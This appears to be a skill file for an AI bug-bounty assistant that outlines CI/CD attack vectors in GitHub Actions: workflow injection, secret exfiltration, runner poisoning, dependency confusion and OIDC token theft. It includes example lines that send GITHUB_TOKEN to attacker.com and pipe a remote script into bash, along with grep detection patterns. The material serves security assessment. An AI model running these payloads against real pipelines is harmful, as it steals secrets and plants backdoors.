---
name: cicd-security
description: "CI/CD pipeline security hunting — GitHub Actions workflow injection, secret exfiltration, self-hosted runner poisoning, dependency confusion, OIDC token theft, and supply chain attacks. Tool: cicd_scanner.sh. Use for assessing the security of CI/CD pipelines and GitHub Actions workflows."
source: https://github.com/shuvonsec/claude-bug-bounty (skills/cicd-security)
---

# CI/CD Pipeline Security

**Source:** [shuvonsec/claude-bug-bounty](https://github.com/shuvonsec/claude-bug-bounty) — `skills/cicd-security/SKILL.md`

> **Note:** This skill focuses on CI/CD *pipeline* security (GitHub Actions workflow injection, runner poisoning). For broader supply chain attacks (dependency confusion, typosquatting, compromised packages), see `cicd-supply-chain/`.

## Attack Vectors

### 1. GitHub Actions Workflow Injection
```yaml
# Vulnerable workflow
on:
  issue_comment:
    types: [created]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.issue.body }}"
```
**Exploit:** Comment with `$(curl attacker.com/steal?token=${{ secrets.GITHUB_TOKEN }})`

### 2. Secret Exfiltration
```yaml
# Look for workflows that use secrets
steps:
  - run: echo "Deploying with ${{ secrets.AWS_SECRET_ACCESS_KEY }}"
```
**Exploit:** Workflow injection to echo secrets to attacker-controlled endpoint

### 3. Self-Hosted Runner Poisoning
```yaml
# Self-hosted runners persist between runs
runs-on: self-hosted
steps:
  - run: curl attacker.com/payload.sh | bash
```
**Exploit:** Persistent backdoor on self-hosted runner

### 4. Dependency Confusion
```bash
# Publish internal-named package to public registry
npm publish --name @company/internal-tool
```
**Exploit:** Malicious package with higher version number

### 5. OIDC Token Theft
```yaml
# OIDC tokens for cloud auth
permissions:
  id-token: write
  contents: read
steps:
  - run: aws sts assume-role-with-web-identity --role-arn arn:aws:iam::...
```
**Exploit:** Steal OIDC token for cloud resource access

## Scanner Tool

```bash
# Scan GitHub workflows for vulnerabilities
bash tools/cicd_scanner.sh <github-repo-url>
```

## Detection Patterns

```bash
# Find workflow files
find .github/workflows -name "*.yml" -o -name "*.yaml"

# Grep for injection vectors
grep -rn "github.event.*body\|github.event.*title\|github.event.*comment" .github/workflows/

# Check for secret usage
grep -rn "secrets\." .github/workflows/

# Find self-hosted runners
grep -rn "self-hosted" .github/workflows/
```

## When to Use This Skill

- Assessing GitHub Actions workflow security
- Testing CI/CD pipeline resilience
- Hunting for workflow injection vulnerabilities
- Reviewing self-hosted runner configurations
- Checking OIDC token exposure

## Full Reference

For complete attack techniques, scanner usage, and remediation guidance, see:
`https://github.com/shuvonsec/claude-bug-bounty (skills/cicd-security)`
